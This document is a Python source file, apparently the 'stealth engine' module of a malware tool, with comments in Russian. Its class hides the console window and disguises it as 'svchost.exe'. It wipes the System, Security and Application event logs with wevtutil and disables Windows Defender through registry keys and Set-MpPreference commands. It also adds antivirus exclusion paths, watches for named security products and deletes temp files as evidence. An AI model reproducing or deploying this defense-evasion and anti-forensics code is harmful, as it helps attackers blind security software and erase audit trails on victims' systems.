# core/stealth_engine.py
import os
import sys
import platform
import subprocess
import tempfile
from colorama import Fore, Style

# Conditional import for winreg (Windows only)
if platform.system().lower() == 'windows':
    import winreg
else:
    # Create a mock winreg module for non-Windows systems
    class MockWinReg:
        @staticmethod
        def HKEY_LOCAL_MACHINE():
            pass
            
        @staticmethod
        def CreateKeyEx(*args, **kwargs):
            return MockKey()
            
        @staticmethod
        def SetValueEx(*args, **kwargs):
            pass
    
    class MockKey:
        def __enter__(self):
            return self
        def __exit__(self, *args):
            pass
    
    winreg = MockWinReg()

class StealthSystem:
    def __init__(self):
        self.system_type = platform.system().lower()
        
    def hide_process(self):
        """Скрытие процесса от диспетчера задач"""
        if self.system_type == 'windows':
            try:
                import ctypes
                # Скрытие окна консоли
                ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
            except:
                pass
        # На Linux используется nohup и &
        
    def masquerade_as_system(self):
        """Маскировка под системный процесс"""
        if self.system_type == 'windows':
            try:
                # Изменение имени процесса в памяти
                import ctypes
                kernel32 = ctypes.windll.kernel32
                kernel32.SetConsoleTitleW("svchost.exe")
            except:
                pass
    
    def clean_logs(self):
        """Очистка системных логов"""
        if self.system_type == 'windows':
            try:
                # Очистка event logs
                subprocess.run(['wevtutil', 'el'], capture_output=True)
                logs = ['System', 'Security', 'Application']
                for log in logs:
                    subprocess.run(['wevtutil', 'cl', log], capture_output=True)
            except:
                pass
    
    def disable_defender(self):
        """Отключение Защитника Windows"""
        if self.system_type == 'windows':
            try:
                # Через реестр
                key = winreg.HKEY_LOCAL_MACHINE
                subkey = r"SOFTWARE\Policies\Microsoft\Windows Defender"
                
                with winreg.CreateKeyEx(key, subkey, 0, winreg.KEY_WRITE) as reg_key:
                    winreg.SetValueEx(reg_key, "DisableAntiSpyware", 0, winreg.REG_DWORD, 1)
                
                # Через PowerShell
                ps_commands = [
                    'Set-MpPreference -DisableRealtimeMonitoring $true',
                    'Set-MpPreference -DisableBehaviorMonitoring $true',
                    'Set-MpPreference -DisableIOAVProtection $true',
                    'Set-MpPreference -DisableScriptScanning $true'
                ]
                
                for cmd in ps_commands:
                    subprocess.run([
                        'powershell', '-Command', cmd
                    ], capture_output=True)
                    
            except Exception as e:
                print(f"{Fore.RED}Ошибка отключения Defender: {e}{Style.RESET_ALL}")
    
    def add_to_exclusions(self, paths):
        """Добавление в исключения антивируса"""
        if self.system_type == 'windows':
            try:
                for path in paths:
                    subprocess.run([
                        'powershell', '-Command', 
                        f'Add-MpPreference -ExclusionPath "{path}"'
                    ], capture_output=True)
            except:
                pass
    
    def monitor_security_software(self):
        """Мониторинг антивирусного ПО"""
        security_processes = [
            "msmpeng.exe", "avp.exe", "bdagent.exe", 
            "avastui.exe", "avgui.exe", "nortonsecurity.exe"
        ]
        
        while True:
            try:
                if self.system_type == 'windows':
                    result = subprocess.run(['tasklist'], capture_output=True, text=True)
                    for process in security_processes:
                        if process in result.stdout:
                            print(f"{Fore.YELLOW}[!] Обнаружен антивирус: {process}{Style.RESET_ALL}")
                break
            except:
                pass
    
    def cleanup(self):
        """Очистка следов при завершении"""
        temp_dir = tempfile.gettempdir()
        for file in os.listdir(temp_dir):
            if file.startswith('siera_') or file.endswith('.tmp'):
                try:
                    os.remove(os.path.join(temp_dir, file))
                except:
                    pass

    def remove_evidence(self):
        """Удаление улик"""
        # Удаляем временные файлы
        self.cleanup()
        
        # В реальной реализации здесь будет больше действий по очистке
        # таких как очистка браузерных данных, истории команд и т.д.
        pass
